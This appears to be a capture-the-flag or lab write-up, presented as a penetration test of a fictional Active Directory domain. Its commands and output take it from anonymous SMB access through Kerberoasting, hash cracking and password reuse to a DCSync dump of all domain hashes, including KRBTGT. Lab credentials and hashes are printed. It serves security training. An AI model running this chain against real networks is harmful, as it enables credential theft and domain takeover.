## Martini — Internal Active Directory Penetration Test

**Category:** Active Directory  
**Difficulty:** Easy  
**Client:** Martini Bars  
**Engagement Type:** Internal black-box pentest

---

### Objective

Martini Bars, an adult beverage company, recently suffered a corporate breach. Following the incident, the compliance and risk team mandated a penetration test of one of the company's branch offices. The Hack Smarter team was authorized to conduct an internal black-box assessment. VPN access to the internal network was provided, but no credentials were issued — all access had to be obtained through the engagement itself.

---

### Synopsis

The assessment began with a standard Nmap scan, which revealed a Windows Active Directory environment. An anonymously accessible SMB share leaked a plaintext credential, which led to a Kerberoasting attack against a service account. The cracked service account password was then found to be reused on a human user account that held Domain Admin rights. From there, a full domain credential dump (DCSync) was performed, retrieving the KRBTGT hash and completing full domain compromise.

---

### Reconnaissance

#### Nmap Scan

A standard service/version scan was run against the single in-scope host:

```bash
nmap -sC -sV 10.0.25.26
```

> `-sC` runs Nmap's default set of safe scripts against each open port (banner grabs, basic info-gathering scripts) — this is what produced the extra detail under ports like 3389 and the `smb2-time` / `ssl-cert` entries below. `-sV` tells Nmap to probe open ports to identify the actual service and version running on them, rather than just guessing from the port number. No `-p` flag was given, so Nmap scanned its default list of ~1000 common ports rather than all 65535 — fine for an initial pass, but worth following up with a full-port scan (`-p-`) later if time allows, in case anything unusual is listening on a high port.

![nmap](./assets/nmap.png)
**Output:**

```bash
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-01 14:48 +0300
Nmap scan report for 10.0.25.26
Host is up (0.43s latency).
Not shown: 987 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-01 11:49:52Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: DRY.MARTINI.BARS, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: DRY.MARTINI.BARS, Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
3389/tcp open  ms-wbt-server
| rdp-ntlm-info:
|   Target_Name: DRY
|   NetBIOS_Domain_Name: DRY
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: DRY.MARTINI.BARS
|   DNS_Computer_Name: DC01.DRY.MARTINI.BARS
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-01T11:50:28+00:00
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.DRY.MARTINI.BARS
| Not valid before: 2026-11-30T11:44:52
|_Not valid after:  2027-06-01T11:44:52
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time:
|   date: 2026-12-01T11:50:26
|_  start_date: N/A
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
|_clock-skew: mean: -1s, deviation: 0s, median: -1s

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 157.13 seconds
```


> Port 88 (Kerberos) being open, alongside 389/3268 (LDAP) and 445 (SMB), is a strong signal that the target is an Active Directory Domain Controller rather than a standalone Windows machine. This combination of ports is effectively the fingerprint of a DC. The `-sC` output also hands over the domain name for free — `DRY.MARTINI.BARS` — straight from the LDAP and RDP service banners, without needing a separate enumeration step.

#### Host Discovery

Since this is confirmed to be an AD environment, NetExec was used to generate the domain's hostnames:

```bash
nxc smb 10.0.25.26 --generate-host host.txt
```

> `nxc` (NetExec, the successor to CrackMapExec) is a Swiss-army-knife tool for interacting with Windows/AD services. Here, it's simply pointed at the target over SMB and asked to resolve and record the domain's computer and DNS names into a file (`host.txt`), based on information the DC exposes about itself.

![generate-hosts](./assets/generate-hosts.png)

**Hosts found:**

```
10.0.25.26     DC01.DRY.MARTINI.BARS DRY.MARTINI.BARS DC01
```

These were added to the local `/etc/hosts` file so that Kerberos-related tools could correctly resolve the domain name:

```bash
echo "10.0.25.26     DC01.DRY.MARTINI.BARS DRY.MARTINI.BARS DC01" | sudo tee -a /etc/hosts
```

![hosts](./assets/hosts.png)

> This step matters more than it looks. Kerberos authentication depends on proper name resolution — if a tool can reach the DC over IP but can't resolve its domain name, TGS/TGT requests made later in the engagement can fail silently, with no clear error pointing back to DNS as the cause.

---

### Enumeration

#### 1. SMB

Shares were listed anonymously, without any credentials:

```bash
smbclient -L //10.0.25.26 -N
```

> `smbclient` is a command-line tool for browsing and interacting with SMB/CIFS shares, much like an FTP client but for Windows file sharing. The `-L` flag lists the shares available on the target, and `-N` suppresses the password prompt, forcing a null (anonymous) session. That this succeeds at all is notable — anonymous share listing is often disabled on hardened environments.

![shares](./assets/shares.png)

**Output:**

```
	Sharename       Type      Comment
	---------       ----      -------
	ADMIN$          Disk      Remote Admin
	C$              Disk      Default share
	IPC$            IPC       Remote IPC
	NETLOGON        Disk      Logon server share 
	notes           Disk      
	SYSVOL          Disk      Logon server share 
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to 10.0.25.26 failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available
```

`ADMIN$`, `C$`, `IPC$`, `NETLOGON`, and `SYSVOL` are all default shares present on virtually every Windows Domain Controller. The share named `notes` is not a default share, making it immediately stand out as worth investigating.

##### Digging into `notes`

Anonymous access to the share was attempted and succeeded:

```bash
smbclient //10.0.25.26/notes -N
```

> This drops into an interactive SMB session for that specific share (again as a null/anonymous session), similar to an FTP prompt, allowing files inside it to be listed and downloaded.

![notes](./assets/notes.png)

The contents were listed:

```bash
smb: \> ls
```

![ls](./assets/ls.png)

A file named `notes.txt` was found and downloaded to the local machine:

```bash
smb: \> get notes.txt
```

![get](./assets/get.png)

Opening the file revealed a set of casual notes along with a credential pair:

![creds](./assets/creds.png)

```
- Order more gin for lakeside
- Look for an engagement ring
- Check that notes works from Linux Mint

creds
mprice:*martini*
```

> It's tempting to assume a username like `mprice` is a typo for `m.price`, since `firstinitial.lastname` is the more common real-world convention. In CTF environments, authors frequently use simplified, flat usernames instead. The safest approach is to trust what the source material says first, and only try variants if the literal value fails.

With this credential, NetExec was used to confirm the account actually exists and is valid (`smbclient` can serve the same purpose):

```bash
nxc smb 10.0.25.26 -u mprice -p '*martini*' --shares
```

> This re-runs the same share enumeration as before, but now authenticated as `mprice` instead of anonymously. If the credential is invalid, NetExec reports an authentication failure instead of the share list — so a successful listing is itself confirmation the password is correct.

![nxc-shares](./assets/nxc-shares.png)


```bash
SMB         10.0.25.26      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:None)
SMB         10.0.25.26      445    DC01             [+] DRY.MARTINI.BARS\mprice:*martini* 
SMB         10.0.25.26      445    DC01             [*] Enumerated shares
SMB         10.0.25.26      445    DC01             Share           Permissions     Remark
SMB         10.0.25.26      445    DC01             -----           -----------     ------
SMB         10.0.25.26      445    DC01             ADMIN$                          Remote Admin
SMB         10.0.25.26      445    DC01             C$                              Default share
SMB         10.0.25.26      445    DC01             IPC$            READ            Remote IPC
SMB         10.0.25.26      445    DC01             NETLOGON        READ            Logon server share 
SMB         10.0.25.26      445    DC01             notes           READ,WRITE      
SMB         10.0.25.26      445    DC01             SYSVOL          READ            Logon server share
```

The `[+]` next to the credential line confirms it is valid.

##### User Enumeration

`rpcclient` was used to enumerate the other users present in the domain:

```bash
rpcclient -U 'mprice%*martini*' 10.0.25.26 -c "enumdomusers"
```

> `rpcclient` talks to the Windows RPC interface directly using the now-valid `mprice` credential. The `enumdomusers` command specifically asks the DC to list every user account that exists in the domain — something that requires at least one authenticated account to query, which is exactly what was just obtained.

![rpcclient](./assets/rpcclient.png)

The output was saved to a file (`rpcclient_out`) and cleaned to extract just the usernames:

```bash
grep -oP 'user:\[\K[^\]]+' rpcclient_out
```

> `rpcclient`'s raw output wraps each username in a longer line like `user:[mprice] rid:[0x450]`. This `grep` uses a lookbehind (`\K`) to discard everything before `user:[` and capture only the text up to the closing bracket, leaving a clean list of plain usernames.

![users](./assets/users.png)

```
Administrator
Guest
krbtgt
mprice
athena.t0
ATHENA_SVC
```

Of these, `krbtgt`, `Administrator`, and `Guest` are built-in AD accounts, `mprice` is the account already in hand, and `athena.t0` / `ATHENA_SVC` stood out as the two unfamiliar, human-looking accounts worth targeting next.

---

### Initial Access

#### Kerberoasting

> These two attacks are often confused because both end in a crackable hash, but they apply to different situations.
> 
> - **AS-REP roasting** targets accounts that have "Do not require Kerberos pre-authentication" set — a misconfiguration. It requires _no credentials at all_, only a username list, because the DC skips the usual password challenge for those accounts.
> - **Kerberoasting** targets accounts with a registered **SPN** (Service Principal Name) — this is completely normal for service accounts and isn't a misconfiguration by itself. It requires at least _one valid, authenticated domain account_, because the attacker needs to ask the DC for a service ticket (TGS), and the DC will hand TGS tickets to any authenticated user without checking whether they're actually allowed to use that service.
> 
> Since a valid credential (`mprice`) was already in hand, Kerberoasting was the correct next move rather than AS-REP roasting.

> An SPN is simply a label that tells the Domain Controller which account runs a given service (e.g. `HTTP/athena.dry.martini.bars`). When a client wants to use that service, it asks the DC for a ticket for that SPN name, and the DC encrypts that ticket with the password hash of whichever account the SPN is registered to. Only accounts that run services have an SPN — ordinary user accounts like `mprice` do not, so only SPN-bearing accounts are Kerberoastable.

```bash
impacket-GetUserSPNs DRY.MARTINI.BARS/mprice:'*martini*' -dc-ip 10.0.25.26 -request -outputfile kerberoast.txt
```

> This command does two things in one pass: it queries LDAP for every account that has an SPN registered, and then — because `-request` is set — it immediately asks the DC for a TGS (service ticket) for each one found, writing the resulting crackable hash(es) to `kerberoast.txt`.

![impacket](./assets/impacket.png)

**Output:**

```
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

ServicePrincipalName         Name        MemberOf                                                         PasswordLastSet             LastLogon  Delegation 
---------------------------  ----------  ---------------------------------------------------------------  --------------------------  ---------  ----------
HTTP/athena.dry.martini.bar  ATHENA_SVC  CN=Remote Management Users,CN=Builtin,DC=DRY,DC=MARTINI,DC=BARS  2026-01-20 21:20:32.856622  <never>               

[-] CCache file is not found. Skipping...
```

The `[-] CCache file is not found. Skipping...` line is expected behavior, not an error — it simply means no cached ticket was reused and fresh authentication was performed with the supplied credentials.

Only one account, `ATHENA_SVC`, carries an SPN (`HTTP/athena.dry.martini.bars`), confirming it as the only Kerberoastable account in the domain. The resulting file contained the following TGS hash:


```bash
$krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$DRY.MARTINI.BARS/ATHENA_SVC*$bb6ecc5b435635e9bab81b09c93164a0$af8e3c22ff2120fbae53ac446d91d5a6586eb8f5b410845f1e6c4b4e14012c79c7ba7326ea5a471764ce04705034dad7ae67fd6f3ddf81ab0c0e4ceaad65ca7fe987214dd4e530c28720019671945025c240eb796ca0abafd1c7bc0cfb9985bf7d33128e95048145bf4d8a3aebc09a4f9ddb69688fbb975e67d9949e7b84ecd25ed261279831ffd513ec7949cb9c331e765de3e985a9c4f84643a8f6a421f337c1354ececdd7e567c500f1d483ea5152b291f00b983eaf6e0796cd1c5b30f29fe444e56345e7159ec0862e306a73b281e5358ba62b425c7c3d9c0448539ca680382b6b8564761a1ba2c8cbf73aa2264f72315ec941ad8f1075f028ba21236cd573057c5994e2df6c57641f03cfb2e6cf78c22dc2861707e753a88d88c2293c99a78712832fd30a91c4cd8e069bf99cc477452aa6d4ee441e604f93f715f3c0f7f01631378d509cb659a3e975c9dbf0e4a0c91e2bcb2ea2d4749b533f0a43a5649ad0bd8a94d860b93dd0ccc77e78d21f0c1f1b2822ef8e14d5212525cf139f3d5a128e91f4c2c96508d73bc24c9bc04fdf80ddb6352eff78a7dfdcccbd0744a0ad86bae55d704e0d2aadb38e473af6a6421205f00585dd9fb489a5ab1c68d122ddd3297d0bbcc9eb923278aee564437732b2b602af06e18ae86b1a8bb6b1abeb8d20411102de100eb9fef1828c63e9e2e6d590b16c753080c2886d76d16b32d7a4ef61f374e187df4806aeb2b1a9f5bb4f38a4f8d47e0569396bd0b8eca538e2ea161788ace62f0d6fcacb829024a042ae9a91780e44835a352e44b756c0c2c40417db949ffb33b54e449a89b3af1b3590e4b95bfeddd56e974a762ddb25cb7a298020c0fa0dcca53f3dd9257e22aa7781b7e7221252e2cfebe9d655b8f533e5d54ccd9fbf377815e1ac87828741596f5f00b1a644a12ff824650a3bb0154bd9a5adec83e14a251309904726fb075f56f1c642050a96eb958743ae70b76041a37d8a6a68c721a1f9f8891ceffed215fe390389e9b161bd41b47cc5a87e6d49fe0a3d3788070bcfd125bd1469175991cd33799e55f1b271edb45320e221ac439459604e14cdd88edbbd45e8e871b2e9312ceb75ae165abc69b79ae02f01f5fd79d0d4f1cf0e3f4c39d11cb6eabb02497cc8111d83e2ae51c06bea507b8bf92682b2b313c0ce6a8b1e8c41e186d0a5f202e759f993e746cbfaffb7af1c9b905aa8531579f3760c14752e05ea0122f5514c6c7ae09d8cd199432b3b504ba4863588702e848097c21db224519ceb092c0ddd64cdff7779e6fc81d8b9a6c8ed6d4e1eafdf72de884522c27480225d56d3d2d4e9fc368607a6af8262c66a25b98da598ca017252d370135a1e87b3940103bb39352e29de82e025a8d5878e660e2ba17426d007f88af3c8c5e02a53c10e51684cd64ca1d2afe245b432a8b099cd927122899f253c90376183f1d6d9d280118a5153f6c8e5e3a9482258951acca9280007c040466d547c031614a93da581cf88
```

**Cracking the hash:**

```bash
hashcat -m 13100 kerberoast.txt /usr/share/wordlists/rockyou.txt
```

> `hashcat` is a GPU-accelerated password-cracking tool. `-m 13100` tells it which hash format to expect — mode 13100 specifically corresponds to Kerberos 5 TGS-REP (etype 23) hashes, which is exactly the format Impacket produced. `rockyou.txt` is the wordlist of candidate passwords to try against the hash.

![hashcat](./assets/hashcat.png)

The password `1dirtymartini` was recovered:

![password](./assets/password.png)

Breaking down what was obtained:

- `ATHENA_SVC` → the account the hash belongs to
- `DRY.MARTINI.BARS/ATHENA_SVC` → the SPN the ticket was requested for
- `1dirtymartini` → the cracked password, **for the `ATHENA_SVC` account**

---

### Lateral Movement — Password Reuse

> `ATHENA_SVC` and `athena.t0` are two separate objects in Active Directory, not the same login. `ATHENA_SVC` is a **service account** — it exists to run a service (here, the HTTP service), and has no interactive login purpose. `athena.t0` is a **human user account** belonging to the person "Athena," used for actual interactive logons. The two accounts just happen to have been set to the same password by whoever configured the domain — a common real-world misconfiguration where an admin reuses a personal password on a service account they manage (or vice versa). Testing a cracked service-account password against the corresponding human account is a standard next step after Kerberoasting.

The cracked password was tested against `athena.t0`:

```bash
evil-winrm -i 10.0.25.26 -u athena.t0 -p '1dirtymartini'
```

> `evil-winrm` is a tool for obtaining an interactive shell over WinRM (Windows Remote Management, port 5985/5986) — the Windows equivalent of SSH for admin-level remote access. `-i` specifies the target IP, `-u`/`-p` the username and password to authenticate with.

![evil-winrm](./assets/evil-winrm.png)

Access was obtained, and `athena.t0` was confirmed to be a Domain Admin account.

---

### Privilege Confirmation — Local vs. Domain Privileges

bash

```bash
whoami -priv
```

> This lists the Windows privileges assigned to the current session on the local machine — things like the ability to back up files, load drivers, or change the system time.

![](./assets/whoami.png)

This list only reports **local machine privileges** — it does not reflect **domain-level** power. Since `athena.t0` is a Domain Admin, the Domain Admins group is automatically added to the local Administrators group on every machine in the domain, so this same 25+ privilege list would appear on any box she logs into. The real distinction between account types is:

- **Local Administrator** — full control of one specific machine only.
- **Domain Admin** — automatically a local admin on every machine in the domain, _plus_ full control over Active Directory itself (password resets, group membership changes, reading the domain database).
- **"The Administrator account"** — the specific built-in account (RID 500); on a Domain Controller, this account is itself a Domain Admin.

The domain-level powers that come with being a Domain Admin — resetting any password, dumping `ntds.dit`, forging Kerberos tickets — don't show up in this local privilege list at all; they're confirmed separately in the next step.

---

### Domain Compromise — KRBTGT Hash

> `krbtgt` is a special, built-in account present in every AD domain, created automatically when the domain is set up. It cannot be deleted, renamed, or logged into directly. Its sole purpose is that its password hash is used to encrypt and sign every Kerberos ticket issued in the domain. When a user authenticates, the Domain Controller issues a TGT (Ticket Granting Ticket) encrypted with the KRBTGT hash; every DC trusts that ticket because it can verify the KRBTGT signature. This makes KRBTGT the root of trust for all Kerberos authentication in the domain.
> 
> Obtaining the KRBTGT hash allows a **Golden Ticket** to be forged — a self-signed TGT for _any_ user, including Domain Admins, without ever touching that user's actual account or password. This is why recovering it is treated as full domain compromise.

The KRBTGT hash, along with every other account hash in the domain, was retrieved via a DCSync-style extraction:

```bash
impacket-secretsdump DRY.MARTINI.BARS/athena.t0:'1dirtymartini'@10.0.25.26 -just-dc-ntlm
```

> `secretsdump` can extract credentials from a Windows target several different ways. The `-just-dc-ntlm` flag specifically tells it to use the DRSUAPI replication protocol — the same mechanism real Domain Controllers use to replicate data between each other — to pull every account's NT hash directly, rather than reading the SAM/SYSTEM registry hives locally (a slower, less reliable path on modern Windows Server builds).

![secretsdump](./assets/secretsdump.png)

**Output:**

bash

```bash
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:d5cad8a9782b2879bf316f56936f1e36:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:22ebc290e67668629c8d0812662a9c51:::
DRY.MARTINI.BARS\mprice:1104:aad3b435b51404eeaad3b435b51404ee:821e97e217ddc6e433ac92e0b92955fc:::
DRY.MARTINI.BARS\athena.t0:1105:aad3b435b51404eeaad3b435b51404ee:5f4ae3ddff03f730dd0f1ab97f5849eb:::
DRY.MARTINI.BARS\ATHENA_SVC:1106:aad3b435b51404eeaad3b435b51404ee:5f4ae3ddff03f730dd0f1ab97f5849eb:::
DC01$:1000:aad3b435b51404eeaad3b435b51404ee:750878f77f3f08907462ef8f8a2158bc:::
```

Notably, the hash dump confirms the password reuse observed earlier — the `athena.t0` and `ATHENA_SVC` NT hashes are identical.

**KRBTGT NT hash:**

```
22ebc290e67668629c8d0812662a9c51
```

With this hash in hand, a Golden Ticket could be forged to impersonate any user in the domain, permanently, without ever touching another account. This represents complete domain compromise and is the flag for this engagement.

---

### Attack Chain Summary

1. Anonymous SMB share (`notes`) leaked a plaintext credential — `mprice:*martini*`
2. Credential validated and used to enumerate domain users via `rpcclient`
3. Kerberoasting against `ATHENA_SVC` (the only SPN-bearing account) yielded a crackable TGS hash
4. Hash cracked offline with hashcat — password `1dirtymartini`
5. Password reuse between the service account `ATHENA_SVC` and the human account `athena.t0` (a Domain Admin) enabled lateral movement
6. DCSync-style dump (`secretsdump -just-dc-ntlm`) extracted all domain hashes, including KRBTGT
7. KRBTGT hash recovery = full domain compromise (Golden Ticket capable)

---

